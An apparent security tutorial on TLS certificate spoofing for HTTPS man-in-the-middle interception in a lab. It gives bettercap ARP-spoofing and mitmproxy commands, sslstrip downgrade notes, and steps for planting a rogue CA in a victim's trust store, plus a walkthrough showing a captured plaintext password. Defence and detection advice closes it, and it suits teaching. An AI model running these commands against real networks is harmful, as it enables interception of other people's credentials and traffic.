# TLS / Certificate Spoofing

Presenting a fraudulent certificate so a victim's "encrypted" session terminates at
you — the crypto half of an HTTPS MITM. ARP/DNS get you in the path; this is how you
read what flows through it.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · lab setup · approaches · walkthrough · why it mostly fails
today · detection & defense.

---

## How it works

TLS trust = the server presents a certificate that (a) chains to a CA the client
trusts and (b) matches the hostname. Break one of those:

```text
Trusted rogue CA   install your CA on the victim (managed device / tricked user) -> you mint valid-looking certs for ANY site
Click-through       self-signed cert + a user who clicks past the warning
Downgrade           strip TLS to HTTP (sslstrip) where the user types http:// or follows a plain link
Weak validation     app ignores cert errors / accepts any CN / no hostname check / no pinning
Stolen key          forge a cert (or just decrypt) with a captured private key
```

## Lab setup

```text
Attacker (Kali)  192.168.56.10   (MITM via ARP/DNS)
Victim           192.168.56.20
```

## Approaches

```bash
# transparent intercepting proxy with its own CA
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.56.20; arp.spoof on"
mitmproxy --mode transparent --showhost        # mints per-host certs from the mitmproxy CA
# (victim must trust the mitmproxy CA — from http://mitm.it — or you planted it)

# downgrade instead of forging (no cert needed) — fails against HSTS
# sslstrip2 + dns2proxy upstream of the MITM

# self-signed for an internal/no-pinning service
openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 365 -nodes -subj "/CN=intranet.lab"
```

---

## Walkthrough — read HTTPS on a device that trusts your CA (managed/lab)

**1. Baseline — the victim gets the real, valid cert:**

```bash
victim$ curl -v https://intranet.lab 2>&1 | grep -i "issuer\|subject"
*  subject: CN=intranet.lab
*  issuer: CN=Lab Internal CA            # the real chain, padlock valid
```

**2. Plant your CA on the test device** (simulates a managed endpoint / tricked user):

```bash
victim$ sudo cp mitmproxy-ca-cert.pem /usr/local/share/ca-certificates/mitm.crt
victim$ sudo update-ca-certificates
```

**3. MITM + mitmproxy, then the victim browses:**

```text
mitmproxy> GET https://intranet.lab/login
           POST https://intranet.lab/login  username=jsmith&password=Spring2026!
# you see full plaintext; the victim still sees a VALID padlock (your cert chains to the trusted CA)
```

## Why it mostly fails on the open internet now

```text
HSTS + preload   browser refuses http:// and refuses to click past a bad cert for preloaded sites
Cert pinning     apps ship the expected key -> a rogue CA's cert is rejected
CT logs          a rogue PUBLICLY-trusted cert for your domain shows up in Certificate Transparency
Hard-fail UIs    modern browsers make click-through deliberately hard
```

Realistic surface today: **managed/endpoint devices where you can plant a CA**,
**internal services with no pinning**, **apps with broken validation**, and **users
who click through**.

## Detection & defense (blue team)

```text
HSTS + preload     force HTTPS, forbid click-through
Certificate pinning in apps/mobile for high-value endpoints
CAA records        restrict which CAs may issue for your domain
CT monitoring      watch crt.sh for unexpected certs on your domains
Trust-store hygiene  don't deploy an interception CA you don't control; audit installed roots
mTLS               mutual certs for internal service-to-service
```

> The MITM position → **ARP Spoofing** / **DNS Spoofing**. Clock tricks that expire
> or re-validate certs → **NTP / Time Spoofing**. Fake sites behind the cert →
> **Web & Domain Spoofing**.

---

<div align="center">

**Author / Gresa Hisa**

</div>
